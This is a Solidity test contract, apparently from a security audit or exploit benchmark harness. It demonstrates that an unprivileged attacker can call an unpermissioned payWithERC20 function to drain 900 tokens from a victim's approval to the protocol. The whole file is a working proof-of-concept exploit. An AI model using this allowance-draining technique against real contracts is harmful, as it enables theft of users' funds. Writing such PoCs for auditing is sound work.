// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_442_L05_r1 is ExhibitHarness {
    address victim = makeAddr("victim");
    address attacker = makeAddr("attacker");

    function _setupState() private {
        // admin config: payment token + costs (normal protocol setup)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // victim funds itself and approves the protocol for normal agent creation
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupState();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // attacker (no role) abuses unpermissioned payWithERC20 to drain victim's allowance
        vm.startPrank(attacker);
        Payment(address(blueprint)).payWithERC20(address(mockToken), 900e18, victim, attacker);
        vm.stopPrank();

        uint256 stolen = mockToken.balanceOf(attacker) - attackerBefore;
        assertEq(stolen, 900e18, "expected theft of victim tokens");
        assertEq(mockToken.balanceOf(victim), 100e18, "victim drained");
    }
}
